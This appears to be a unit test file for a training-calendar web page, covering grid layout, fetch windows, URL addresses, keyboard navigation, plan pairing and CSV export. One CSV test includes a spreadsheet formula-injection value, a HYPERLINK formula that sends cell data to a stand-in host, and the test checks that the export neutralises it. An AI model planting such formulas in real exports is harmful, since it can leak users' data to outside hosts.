/**
 * Scenario: the calendar page lays out a month as six weeks from the read's first weekday, asks
 * the source for the plan of a month it has never fetched, trims a crowded day to the room its cell
 * has, and keeps the month, the sport filter and the open item in its address.
 */

import { loadLocale } from '@/i18n/localeBundles';
import {
  acceptFill,
  addLine,
  lineSportChoices,
  moveLine,
  placeLine,
  typedDraft,
} from '../../../web/connect/calendarLines';
import {
  calendarCsv,
  type CsvWords,
  daySelected,
  itemSelected,
  lineName,
  lineOf,
  sourcePlan,
  calendarRoute,
  dayItems,
  pairIndex,
  pairRows,
  planState,
  weekPlanned,
  type CalendarActivity,
  type CalendarDay,
  type CalendarWeek,
  type PlannedEvent,
  focusMove,
  gridDays,
  gridSpan,
  monthNotes,
  owedFetch,
  overflow,
  readCalendarRoute,
  switchView,
  viewOf,
  isoWeekText,
  parseIsoWeek,
  stepBarShares,
  weekAsk,
  weekFocusMove,
  weekDays,
  yearStep,
  yearView,
  yearWeekMove,
  yearScreenAsk,
  type CalendarAddress,
  type CalendarScreen,
} from '../../../web/connect/calendarPage';
import { changesOf } from '../../../web/connect/comparison';
import { parse, write } from '../../../web/connect/router';

const MONDAY = 1;
const SUNDAY = 7;

describe('the changes a week may draw', () => {
  const stats = (totalTss: number, loadlessCount = 0) =>
    ({ totalDuration: 0, totalDistance: 0, totalTss, loadlessCount }) as never;
  const week = (over: Record<string, unknown>) =>
    ({
      currentStats: stats(240),
      previousStats: stats(240),
      currentCoverage: 'loaded',
      previousCoverage: 'loaded',
      load: null,
      ...over,
    }) as never;

  it('draws none while the earlier week is not fully held, and says so', () => {
    const changes = changesOf(week({ previousCoverage: 'notFetched' }));
    expect(changes).toEqual({ figures: false, load: false, note: { key: 'partial' } });
  });

  it('draws the counts but not the load where most of this week has no load', () => {
    const changes = changesOf(week({ currentStats: stats(60, 3) }));
    expect(changes).toEqual({ figures: true, load: false, note: { key: 'loadless', n: 3 } });
  });

  it('draws the load the engine gave a move for', () => {
    const load = { glyph: '↑', percent: 10, change: 10 };
    expect(changesOf(week({ load }))).toEqual({ figures: true, load: true, note: null });
  });

  it('draws a rise after a fully held week with no load', () => {
    const changes = changesOf(week({ previousStats: stats(0) }));
    expect(changes).toEqual({ figures: true, load: true, note: null });
  });
});

describe('the month grid', () => {
  // October 2026 opens on a Thursday.
  const october = { year: 2026, month: 10 };

  it('holds 42 days from the first weekday on or before the first of the month', () => {
    const days = gridDays(october, MONDAY);
    expect(days).toHaveLength(42);
    expect(days[0]).toBe('2026-09-28');
    expect(days[3]).toBe('2026-10-01');
    expect(days[41]).toBe('2026-11-08');
  });

  it('starts on the weekday the read names', () => {
    const days = gridDays(october, SUNDAY);
    expect(days[0]).toBe('2026-09-27');
    expect(days[4]).toBe('2026-10-01');
    expect(days).toHaveLength(42);
  });

  it('starts on the first itself when the month opens on the first weekday', () => {
    // June 2026 opens on a Monday.
    expect(gridDays({ year: 2026, month: 6 }, MONDAY)[0]).toBe('2026-06-01');
  });

  it('crosses a year end in order, every day once', () => {
    const days = gridDays({ year: 2026, month: 12 }, MONDAY);
    expect(days[0]).toBe('2026-11-30');
    expect(days).toContain('2026-12-31');
    expect(days).toContain('2027-01-01');
    expect(new Set(days).size).toBe(42);
    expect([...days].sort()).toEqual(days);
  });

  it('spans the grid from its first to its last day', () => {
    expect(gridSpan(october, MONDAY)).toEqual({ oldest: '2026-09-28', newest: '2026-11-08' });
  });
});

describe('the fetch a month owes', () => {
  const span = { oldest: '2026-09-28', newest: '2026-11-08' };

  it('owes nothing for a grid inside the stored planned window', () => {
    expect(owedFetch(span, { oldest: '2026-09-01', newest: '2026-12-31' }, [], true)).toBeNull();
  });

  it('owes exactly the grid span for a grid outside the stored window', () => {
    expect(owedFetch(span, { oldest: '2027-01-01', newest: '2027-03-01' }, [], true)).toEqual(span);
  });

  it('owes the grid span for a grid the stored window covers only in part', () => {
    expect(owedFetch(span, { oldest: '2026-10-01', newest: '2026-12-31' }, [], true)).toEqual(span);
  });

  it('owes the grid span when nothing is stored', () => {
    expect(owedFetch(span, null, [], true)).toEqual(span);
  });

  it('owes nothing once a fetch has covered the grid, though it stored no event', () => {
    expect(
      owedFetch(span, null, [{ oldest: '2026-09-01', newest: '2026-11-30' }], true)
    ).toBeNull();
  });

  it('owes nothing when the library has no source that serves a plan', () => {
    expect(owedFetch(span, null, [], false)).toBeNull();
    expect(owedFetch(span, { oldest: '2027-01-01', newest: '2027-03-01' }, [], false)).toBeNull();
  });
});

describe('a crowded day', () => {
  it('shows two of five in room for three, and counts the other three', () => {
    expect(overflow(['a', 'b', 'c', 'd', 'e'], 3)).toEqual({ shown: ['a', 'b'], more: 3 });
  });

  it('shows every item that fits, with no count', () => {
    expect(overflow(['a', 'b', 'c'], 3)).toEqual({ shown: ['a', 'b', 'c'], more: 0 });
    expect(overflow([], 3)).toEqual({ shown: [], more: 0 });
  });
});

describe('the address', () => {
  const roundTrip = (address: CalendarAddress) =>
    readCalendarRoute(parse(write(calendarRoute(address))));

  it('round-trips the month, the sports and an open activity', () => {
    const address: CalendarAddress = {
      month: { year: 2026, month: 10 },
      year: null,
      week: null,
      sports: ['Ride', 'Run'],
      selected: { kind: 'activity', id: 'i123' },
    };
    expect(write(calendarRoute(address))).toBe(
      '#/calendar/2026-10?sport=Ride%2CRun&item=activity%3Ai123'
    );
    expect(roundTrip(address)).toEqual(address);
  });

  it('round-trips an open planned event and an open day', () => {
    const event: CalendarAddress = {
      month: { year: 2027, month: 1 },
      year: null,
      week: null,
      sports: [],
      selected: { kind: 'event', id: 42 },
    };
    const day: CalendarAddress = {
      month: { year: 2027, month: 1 },
      year: null,
      week: null,
      sports: [],
      selected: { kind: 'day', day: '2027-01-14' },
    };
    expect(roundTrip(event)).toEqual(event);
    expect(roundTrip(day)).toEqual(day);
  });

  it('writes no month for the month on view by default, and reads none back', () => {
    const address: CalendarAddress = {
      month: null,
      year: null,
      week: null,
      sports: [],
      selected: null,
    };
    expect(write(calendarRoute(address))).toBe('#/calendar');
    expect(roundTrip(address)).toEqual(address);
  });
});

describe('the focused day under the keys', () => {
  it('moves by a day across a week boundary', () => {
    expect(focusMove('2026-10-04', 'ArrowRight')).toBe('2026-10-05');
    expect(focusMove('2026-10-05', 'ArrowLeft')).toBe('2026-10-04');
  });

  it('moves by a week across a month boundary', () => {
    expect(focusMove('2026-10-29', 'ArrowDown')).toBe('2026-11-05');
    expect(focusMove('2026-10-02', 'ArrowUp')).toBe('2026-09-25');
  });

  it('moves a month on the same date, held to the last day of a shorter month', () => {
    expect(focusMove('2026-10-14', 'PageDown')).toBe('2026-11-14');
    expect(focusMove('2026-03-31', 'PageUp')).toBe('2026-02-28');
    expect(focusMove('2026-12-31', 'PageDown')).toBe('2027-01-31');
  });

  it('leaves any other key alone', () => {
    expect(focusMove('2026-10-14', 'Enter')).toBeNull();
  });
});

describe('planned against done', () => {
  const activity = (id: string, over: Partial<CalendarActivity> = {}) =>
    ({
      id,
      name: 'Morning ride',
      sportType: 'Ride',
      movingTime: 3_600,
      distance: 30_000,
      trainingLoad: 60,
      plannedEventId: null,
      ...over,
    }) as CalendarActivity;
  const event = (id: number, over: Partial<PlannedEvent> = {}) =>
    ({
      id,
      name: 'Tempo',
      day: '2026-10-05',
      sport: 'Ride',
      category: 'workout',
      movingTime: 3_000,
      distance: null,
      trainingLoad: 50,
      pairedActivityId: null,
      ...over,
    }) as PlannedEvent;
  const day = (activities: CalendarActivity[], events: PlannedEvent[]) =>
    ({ date: '2026-10-05', activities, events, lines: [] }) as unknown as CalendarDay;

  it('collapses a paired event and its activity to one item carrying both', () => {
    const paired = day([activity('i1')], [event(7, { pairedActivityId: 'i1' })]);
    const items = dayItems(paired, [], pairIndex([paired]));
    expect(items).toHaveLength(1);
    expect(items[0]).toMatchObject({ kind: 'pair', activity: { id: 'i1' }, event: { id: 7 } });
  });

  it('pairs from the activity naming the event as well', () => {
    const paired = day([activity('i1', { plannedEventId: 7 })], [event(7)]);
    expect(dayItems(paired, [], pairIndex([paired]))).toHaveLength(1);
  });

  it('keeps an unpaired event and an unrelated activity as two items', () => {
    const apart = day([activity('i1')], [event(7)]);
    expect(dayItems(apart, [], pairIndex([apart])).map((item) => item.kind)).toEqual([
      'activity',
      'event',
    ]);
  });

  it('lists a pair under the sport filter of its activity', () => {
    const paired = day([activity('i1')], [event(7, { pairedActivityId: 'i1' })]);
    expect(dayItems(paired, ['Run'], pairIndex([paired]))).toHaveLength(0);
    expect(dayItems(paired, ['Ride'], pairIndex([paired]))).toHaveLength(1);
  });

  it('labels an unpaired workout yesterday as unpaired and the same one tomorrow as planned', () => {
    const none = new Map();
    expect(planState(event(7, { day: '2026-10-04' }), '2026-10-05', none)).toBe('unpaired');
    expect(planState(event(7, { day: '2026-10-06' }), '2026-10-05', none)).toBe('planned');
    expect(planState(event(7, { day: '2026-10-05' }), '2026-10-05', none)).toBe('planned');
  });

  it('labels an event paired with an activity the library does not hold as paired, with no activity', () => {
    const lost = day([], [event(7, { pairedActivityId: 'gone' })]);
    const pairs = pairIndex([lost]);
    expect(planState(lost.events[0] as PlannedEvent, '2026-10-20', pairs)).toBe('paired');
    expect(pairs.size).toBe(0);
    expect(dayItems(lost, [], pairs).map((item) => item.kind)).toEqual(['event']);
  });

  it('labels no state for a note', () => {
    expect(
      planState(event(7, { category: 'note', day: '2026-10-01' }), '2026-10-05', new Map())
    ).toBeNull();
  });

  it('reads the rows of a pair from the engine, with no difference', () => {
    const rows = [
      {
        kind: 'time',
        category: null,
        exerciseName: null,
        label: '',
        planned: { kind: 'seconds', value: 3_000, source: null, sets: [] },
        done: { kind: 'seconds', value: 3_600, source: null, sets: [] },
      },
    ];
    const paired = {
      ...activity('i1'),
      beside: { showPlanned: true, rows, steps: [] },
    } as CalendarActivity;
    expect(pairRows(paired)).toEqual(rows);
    expect(pairRows(activity('i2'))).toEqual([]);
  });

  it('reads the week planned time and load from the read, none when nothing is planned', () => {
    const week = (plannedDuration: number, plannedLoad: number) =>
      ({ plannedDuration, plannedLoad }) as CalendarWeek;
    expect(weekPlanned(week(18_000, 300))).toEqual({ time: 18_000, load: 300 });
    expect(weekPlanned(week(0, 0))).toBeNull();
  });
});

describe('the notes a month earns', () => {
  const october = { year: 2026, month: 10 };
  const run = { id: 'a1', sportType: 'Run' };
  const ride = { id: 'a2', sportType: 'Ride' };
  const workout = { id: 7, sport: 'Run' };
  const day = (date: string, activities: object[], events: object[]) =>
    ({ date, activities, events, lines: [] }) as unknown as Parameters<
      typeof monthNotes
    >[0][number];

  it('says nothing is planned for a month with activities and no planned events', () => {
    const days = [day('2026-10-03', [run], [])];
    expect(monthNotes(days, october, [])).toEqual(['nothingPlanned']);
  });

  it('says there are no activities for a month with planned events and none done', () => {
    const days = [day('2026-10-03', [], [workout])];
    expect(monthNotes(days, october, [])).toEqual(['noActivities']);
  });

  it('gives no note when both are present', () => {
    const days = [day('2026-10-03', [run], [workout])];
    expect(monthNotes(days, october, [])).toEqual([]);
  });

  it('counts only the days of the month, not the grid days around it', () => {
    const days = [day('2026-09-30', [run], [workout]), day('2026-10-03', [ride], [])];
    expect(monthNotes(days, october, [])).toEqual(['nothingPlanned']);
  });

  it('reads the sport filter, so a filter that hides every activity says so', () => {
    const days = [day('2026-10-03', [run], [workout])];
    expect(monthNotes(days, october, ['Ride'])).toEqual(['empty']);
  });
});

describe('the year view', () => {
  const week = (start: string, end: string, load: number, plannedLoad = 0) =>
    ({
      start,
      end,
      partial: false,
      plannedDuration: 0,
      plannedLoad,
      comparison: { currentStats: { totalTss: load } },
    }) as unknown as CalendarScreen['weeks'][number];
  const event = (id: number, day: string, category: string, fitness: number | null = null) =>
    ({ id, day, name: `event ${id}`, category, fitness, sport: 'Ride' }) as never;
  const screen = (
    events: unknown[],
    weeks = [
      week('2026-10-05', '2026-10-11', 300, 0),
      week('2026-10-12', '2026-10-18', 0, 250),
      week('2026-10-19', '2026-10-25', 0, 0),
    ]
  ) =>
    ({
      today: '2026-10-14',
      firstWeekday: 1,
      plannedWindow: null,
      planSource: true,
      weeks,
      days: (events as { day: string }[]).map((e) => ({
        date: e.day,
        activities: [],
        events: [e],
        lines: [],
      })),
    }) as unknown as CalendarScreen;

  it('asks the weeks grain for the whole year', () => {
    expect(yearScreenAsk(2026, 1000)).toEqual({
      oldest: '2026-01-01',
      newest: '2026-12-31',
      nowWallSeconds: 1000,
      grain: 'weeks',
    });
  });

  it('draws one bar for each week the read sent and none it did not', () => {
    const view = yearView(screen([]));
    expect(view.weeks.map((w) => w.start)).toEqual(['2026-10-05', '2026-10-12', '2026-10-19']);
    expect(view.weeks.map((w) => w.done)).toEqual([300, 0, 0]);
  });

  it('outlines planned load only on a week that has some', () => {
    expect(yearView(screen([])).weeks.map((w) => w.planned)).toEqual([null, 250, null]);
  });

  it('marks the week that holds a race on a Wednesday, and no other', () => {
    const view = yearView(screen([event(1, '2026-10-14', 'race')]));
    expect(view.weeks.map((w) => w.markers.map((m) => m.name))).toEqual([[], ['event 1'], []]);
  });

  it('marks races, targets and season starts, not workouts or notes', () => {
    const view = yearView(
      screen([
        event(1, '2026-10-06', 'workout'),
        event(2, '2026-10-07', 'note'),
        event(3, '2026-10-08', 'target'),
        event(4, '2026-10-09', 'season'),
        event(5, '2026-10-10', 'other'),
      ])
    );
    expect(view.weeks[0]?.markers.map((m) => m.category)).toEqual(['target', 'season']);
  });

  it('draws no marker for an event outside the weeks sent', () => {
    expect(
      yearView(screen([event(1, '2027-03-03', 'race')])).weeks.flatMap((w) => w.markers)
    ).toEqual([]);
  });

  it('draws a projection through the planned days that carry one, in day order', () => {
    const view = yearView(
      screen([
        event(1, '2026-10-20', 'workout', 61),
        event(2, '2026-10-13', 'workout', 58),
        event(3, '2026-10-15', 'workout', null),
      ])
    );
    expect(view.projection).toEqual([
      { day: '2026-10-13', fitness: 58 },
      { day: '2026-10-20', fitness: 61 },
    ]);
  });

  it('draws no projection when no planned day carries one', () => {
    expect(yearView(screen([event(1, '2026-10-13', 'workout', null)])).projection).toEqual([]);
  });
});

describe('the year view address and keys', () => {
  it('holds the year as the path id, and reads it back', () => {
    const address: CalendarAddress = {
      month: null,
      year: 2027,
      week: null,
      sports: [],
      selected: null,
    };
    expect(write(calendarRoute(address))).toBe('#/calendar/2027');
    expect(readCalendarRoute(parse('#/calendar/2027'))).toEqual(address);
  });

  it('reads a month as a month and no year', () => {
    const read = readCalendarRoute(parse('#/calendar/2027-02'));
    expect(read.year).toBeNull();
    expect(read.month).toEqual({ year: 2027, month: 2 });
  });

  it('moves the focused week by a week and a year by Page Up and Page Down', () => {
    expect(yearWeekMove('2026-12-28', 'ArrowRight')).toBe('2027-01-04');
    expect(yearWeekMove('2026-01-05', 'ArrowLeft')).toBe('2025-12-29');
    expect(yearWeekMove('2026-01-05', 'Enter')).toBeNull();
    expect(yearStep('PageUp')).toBe(-1);
    expect(yearStep('PageDown')).toBe(1);
    expect(yearStep('ArrowUp')).toBeNull();
  });
});

describe('the view switch', () => {
  const month: CalendarAddress = {
    month: { year: 2026, month: 10 },
    year: null,
    week: null,
    sports: ['Run'],
    selected: { kind: 'day', day: '2026-10-14' },
  };

  it('reads Month for a month address and Year for a year address', () => {
    expect(viewOf(month)).toBe('month');
    expect(viewOf({ ...month, month: null })).toBe('month');
    expect(viewOf({ ...month, month: null, year: 2026 })).toBe('year');
  });

  it('writes the year address the Year view reads, keeping the sport filter and dropping the open item', () => {
    const next = switchView(month, 'year', '2026-12-10');
    expect(next).toEqual({
      month: { year: 2026, month: 10 },
      year: 2026,
      week: null,
      sports: ['Run'],
      selected: null,
    });
    expect(write(calendarRoute(next))).toBe('#/calendar/2026?sport=Run');
  });

  it('opens Month on the month of today inside the year shown, else on its January', () => {
    const year: CalendarAddress = {
      month: null,
      year: 2026,
      week: null,
      sports: [],
      selected: null,
    };
    expect(switchView(year, 'month', '2026-12-10').month).toEqual({ year: 2026, month: 12 });
    expect(switchView(year, 'month', '2027-03-02').month).toEqual({ year: 2026, month: 1 });
    expect(switchView(year, 'month', '2026-12-10').year).toBeNull();
  });

  it('leaves the address alone when the view chosen is the one shown', () => {
    expect(switchView(month, 'month', '2026-12-10')).toEqual(month);
  });
});

describe('the week view address', () => {
  const roundTrip = (address: CalendarAddress) =>
    readCalendarRoute(parse(write(calendarRoute(address))));
  const base: CalendarAddress = {
    month: null,
    year: null,
    week: null,
    sports: [],
    selected: null,
  };

  it('names a week by its ISO year and week', () => {
    expect(isoWeekText('2026-10-15')).toBe('2026-W42');
    expect(isoWeekText('2026-10-12')).toBe('2026-W42');
    expect(isoWeekText('2026-10-18')).toBe('2026-W42');
  });

  it('puts the days of a late December in the next ISO year and of an early January in the last', () => {
    expect(isoWeekText('2026-12-31')).toBe('2026-W53');
    expect(isoWeekText('2027-01-01')).toBe('2026-W53');
    expect(isoWeekText('2027-01-04')).toBe('2027-W01');
    expect(isoWeekText('2024-12-30')).toBe('2025-W01');
  });

  it('reads an address back to the Monday of its week, across a year boundary', () => {
    expect(parseIsoWeek('2026-W53')).toBe('2026-12-28');
    expect(parseIsoWeek('2025-W01')).toBe('2024-12-30');
    expect(parseIsoWeek('2026-W42')).toBe('2026-10-12');
    for (const day of ['2024-12-30', '2026-12-28', '2027-01-01', '2021-01-03']) {
      const monday = parseIsoWeek(isoWeekText(day)) as string;
      expect(weekDays(monday)).toContain(day);
    }
  });

  it('rejects a week that does not exist', () => {
    expect(parseIsoWeek('2027-W53')).toBeNull();
    expect(parseIsoWeek('2026-W00')).toBeNull();
    expect(parseIsoWeek('2026-W54')).toBeNull();
    expect(parseIsoWeek('2026-10')).toBeNull();
    expect(parseIsoWeek(null)).toBeNull();
  });

  it('round-trips the week with the sport filter and an open event', () => {
    const address = {
      ...base,
      week: '2026-12-28',
      sports: ['Ride'],
      selected: { kind: 'event', id: 7 },
    } as CalendarAddress;
    expect(write(calendarRoute(address))).toBe('#/calendar/2026-W53?sport=Ride&item=event%3A7');
    expect(roundTrip(address)).toEqual(address);
  });

  it('reads a malformed week as no week and a week as no month or year', () => {
    expect(readCalendarRoute(parse('#/calendar/2027-W53')).week).toBeNull();
    const read = readCalendarRoute(parse('#/calendar/2026-W42'));
    expect(read.month).toBeNull();
    expect(read.year).toBeNull();
    expect(viewOf(read)).toBe('week');
  });

  it('asks for the seven days at the days grain', () => {
    expect(weekAsk('2026-10-12', 1_700_000_000)).toEqual({
      oldest: '2026-10-12',
      newest: '2026-10-18',
      nowWallSeconds: 1_700_000_000,
      grain: 'days',
    });
  });

  it('switches to the week of today when it is in the month or year shown, else to the first week', () => {
    const month: CalendarAddress = { ...base, month: { year: 2026, month: 10 } };
    expect(switchView(month, 'week', '2026-10-15').week).toBe('2026-10-12');
    expect(switchView(month, 'week', '2026-12-10').week).toBe('2026-09-28');
    const year: CalendarAddress = { ...base, year: 2026 };
    expect(switchView(year, 'week', '2026-12-10').week).toBe('2026-12-07');
    expect(switchView(year, 'week', '2027-03-02').week).toBe('2025-12-29');
  });

  it('leaves the week for the month it starts in or the year it is in', () => {
    const week: CalendarAddress = { ...base, week: '2026-12-28' };
    const month = switchView(week, 'month', '2026-12-10');
    expect(month.week).toBeNull();
    expect(month.month).toEqual({ year: 2026, month: 12 });
    const year = switchView(week, 'year', '2026-12-10');
    expect(year.week).toBeNull();
    expect(year.year).toBe(2026);
  });

  it('round-trips the address a switch to Week writes, keeping the sport filter', () => {
    const month: CalendarAddress = {
      ...base,
      month: { year: 2026, month: 10 },
      sports: ['Run'],
    };
    const next = switchView(month, 'week', '2026-10-15');
    expect(write(calendarRoute(next))).toBe('#/calendar/2026-W42?sport=Run');
    expect(roundTrip(next)).toEqual(next);
  });

  it('moves the focused day by a day and the week by a week', () => {
    expect(weekFocusMove('2026-10-14', 'ArrowRight')).toBe('2026-10-15');
    expect(weekFocusMove('2026-10-18', 'ArrowRight')).toBe('2026-10-19');
    expect(weekFocusMove('2026-10-14', 'PageUp')).toBe('2026-10-07');
    expect(weekFocusMove('2026-10-14', 'PageDown')).toBe('2026-10-21');
    expect(weekFocusMove('2026-10-14', 'Enter')).toBeNull();
  });
});

describe('the step bar', () => {
  it('gives each block a share in proportion to its seconds', () => {
    const shares = stepBarShares([
      { seconds: 600, zone: 2, rest: false },
      { seconds: 300, zone: 5, rest: false },
      { seconds: 300, zone: null, rest: true },
    ]);
    expect(shares.map((block) => block.share)).toEqual([0.5, 0.25, 0.25]);
  });

  it('marks the rest block as rest and gives it no zone', () => {
    const shares = stepBarShares([
      { seconds: 600, zone: 2, rest: false },
      { seconds: 300, zone: 4, rest: true },
    ]);
    expect(shares[0]).toMatchObject({ rest: false, zone: 2 });
    expect(shares[1]).toMatchObject({ rest: true, zone: null });
  });

  it('draws nothing for a plan with no seconds, and no negative width', () => {
    expect(stepBarShares([])).toEqual([]);
    expect(stepBarShares([{ seconds: 0, zone: 1, rest: false }])).toEqual([]);
    const shares = stepBarShares([
      { seconds: -5, zone: 1, rest: false },
      { seconds: 10, zone: 2, rest: false },
    ]);
    expect(shares.map((block) => block.share)).toEqual([0, 1]);
  });
});

describe('the calendar as CSV', () => {
  const words = {
    header: {
      day: 'Day',
      kind: 'Kind',
      owner: 'Owner',
      name: 'Name',
      sport: 'Sport',
      time: 'Time',
      distance: 'Distance',
      load: 'Load',
    },
    done: 'Done',
    planned: 'Planned',
    owners: { athlete: 'Athlete', source: 'Coach' },
    day: (day: string) => day,
    sport: (sport: string) => sport,
    time: (seconds: number) => String(seconds),
    distance: (metres: number) => String(metres),
  } satisfies CsvWords;

  it('writes a name a spreadsheet would run as a formula with an apostrophe before it', () => {
    const day = {
      date: '2026-10-06',
      activities: [
        {
          id: 'a1',
          name: '-10 min easy',
          sportType: 'Run',
          movingTime: 600,
          distance: 2000,
          trainingLoad: 5,
        },
      ],
      events: [
        {
          owner: 'source',
          id: 7,
          key: '7',
          line: null,
          name: '=HYPERLINK("https://example.test/?"&B2,"Session")',
          day: '2026-10-06',
          sport: 'Run',
          movingTime: 3600,
          distance: null,
          trainingLoad: null,
        },
      ],
      lines: [],
    };
    expect(calendarCsv([day as never], [], words)).toBe(
      [
        'Day,Kind,Owner,Name,Sport,Time,Distance,Load',
        "2026-10-06,Done,,'-10 min easy,Run,600,2000,5",
        '2026-10-06,Planned,Coach,"\'=HYPERLINK(""https://example.test/?""&B2,""Session"")",Run,3600,,',
        '',
      ].join('\r\n')
    );
  });
});

describe("the athlete's own lines beside a source's events", () => {
  const line = (id: string, day: string | null) => ({
    id,
    week: '2026-10-05',
    day,
    sport: 'Run',
    text: 'Easy hour',
    savedWorkoutId: null,
    savedWorkoutName: null,
    copiedFromActivityId: null,
    activityIds: [],
    kind: 'session',
    endDay: day,
    startsAt: null,
    plannedSeconds: 3600,
    plannedMetres: null,
    targetLoad: null,
    note: 'Bring gels',
    workoutId: null,
    priority: null,
    goalSeconds: null,
    seriesId: null,
    onlyInVeloq: false,
    position: 0,
    createdAt: 1,
    updatedAt: 1,
  });
  const read = {
    today: '2026-10-07',
    firstWeekday: 1,
    plannedWindow: null,
    planSource: true,
    days: [
      {
        date: '2026-10-06',
        activities: [],
        events: [
          {
            owner: 'source',
            id: 7,
            key: '7',
            line: null,
            name: 'Tempo',
            day: '2026-10-06',
            sport: 'Ride',
          },
          {
            owner: 'athlete',
            id: null,
            key: 'line-a',
            line: line('line-a', '2026-10-06'),
            name: 'Easy hour',
            day: '2026-10-06',
            sport: 'Run',
          },
        ],
      },
    ],
    weeks: [{ start: '2026-10-05', end: '2026-10-11', undated: [line('line-b', null)] }],
  } as never;

  it('opens each one under its own address on one day', () => {
    const screen = sourcePlan(read);
    const items = dayItems(screen.days[0] as CalendarDay, []);
    expect(items.map((item) => item.kind)).toEqual(['event', 'line']);
    expect(items.map(itemSelected)).toEqual([
      { kind: 'event', id: 7 },
      { kind: 'line', key: 'line-a' },
    ]);
    const address = (selected: CalendarAddress['selected']): CalendarAddress => ({
      month: null,
      year: null,
      week: null,
      sports: [],
      selected,
    });
    for (const selected of [
      { kind: 'line' as const, key: 'line-a' },
      { kind: 'event' as const, id: 7 },
    ]) {
      expect(readCalendarRoute(calendarRoute(address(selected))).selected).toEqual(selected);
      expect(daySelected(screen.days, selected)).toBe('2026-10-06');
    }
  });

  it('finds a line on a day and a line on none by its key', () => {
    const screen = sourcePlan(read);
    expect(lineOf(screen, 'line-a')?.day).toBe('2026-10-06');
    expect(lineOf(screen, 'line-b')?.day).toBeNull();
    expect(lineOf(screen, 'missing')).toBeNull();
  });

  it('is not a done activity for the note a month earns', () => {
    const screen = sourcePlan(read);
    const only = { ...screen.days[0], events: [] } as CalendarDay;
    expect(monthNotes([only], { year: 2026, month: 10 }, [])).toEqual(['noActivities']);
  });

  it('answers each write with the writes that take it back', () => {
    const added = addLine(typedDraft('2026-10-05', null, ' Run ', ' Easy hour '));
    expect(added.writes[0]?.params).toMatchObject({ draft: { sport: 'Run', text: 'Easy hour' } });
    expect(added.undo([{ before: [], after: [{ id: 'new-1' }] }])).toEqual([
      { method: 'calendar.weekRemove', params: { id: 'new-1' } },
    ]);
    const before = line('line-a', '2026-10-06');
    const placed = placeLine(before as never, null);
    // An edit leaves a field it sends empty as it was, so the undo names each empty one.
    expect(placed.undo([{ before: [before], after: [] }])).toEqual([
      {
        method: 'calendar.weekEdit',
        params: {
          id: 'line-a',
          draft: expect.objectContaining({
            day: '2026-10-06',
            plannedSeconds: 3600,
            note: 'Bring gels',
          }),
          clear: [
            'startsAt',
            'plannedMetres',
            'targetLoad',
            'workoutId',
            'priority',
            'goalSeconds',
            'seriesId',
          ],
        },
      },
    ]);
    const other = line('line-c', '2026-10-07');
    const undone = moveLine(before as never, -1, true).undo([
      { before: [before, other], after: [] },
    ]);
    expect(undone.map((w) => w.method)).toEqual(['calendar.weekEdit', 'calendar.weekEdit']);
    expect(undone.map((w) => (w.params as { id: string }).id)).toEqual(['line-a', 'line-c']);
    expect(
      acceptFill('2026-10-12', []).undo([{ before: [], after: [{ id: 'a' }, { id: 'b' }] }])
    ).toHaveLength(2);
  });
});

describe('a line’s name', () => {
  /** The phone's own names for the sports, read from the English bundle the page is built on. */
  const enGB = loadLocale('en-GB') as { activityTypes: Record<string, string> };
  const sportName = (sport: string) => enGB.activityTypes[sport] ?? sport;
  const line = (over: { text?: string; savedWorkoutName?: string | null; sport?: string }) => ({
    text: '',
    savedWorkoutName: null,
    sport: 'WeightTraining',
    ...over,
  });

  it('is the sport in the athlete’s words when the line has no text', () => {
    expect(lineName(line({}), sportName)).toBe('Weight Training');
  });

  it('is the text first, then the saved workout’s name, before the sport', () => {
    expect(lineName(line({ text: 'Intervals' }), sportName)).toBe('Intervals');
    expect(lineName(line({ savedWorkoutName: 'Leg day' }), sportName)).toBe('Leg day');
  });

  it('is the sport’s name for a sport the bundle does not name, the code itself', () => {
    expect(lineName(line({ sport: 'Yoga' }), sportName)).toBe('Yoga');
  });
});

describe('the sports a line’s add form offers', () => {
  it('offers the phone’s sports in the phone’s order', () => {
    expect(lineSportChoices('Ride')).toEqual([
      'Ride',
      'Run',
      'Swim',
      'WeightTraining',
      'Walk',
      'Workout',
    ]);
  });

  it('offers a sport the phone does not list ahead of them, so the line keeps it', () => {
    expect(lineSportChoices('Yoga')).toEqual([
      'Yoga',
      'Ride',
      'Run',
      'Swim',
      'WeightTraining',
      'Walk',
      'Workout',
    ]);
  });
});
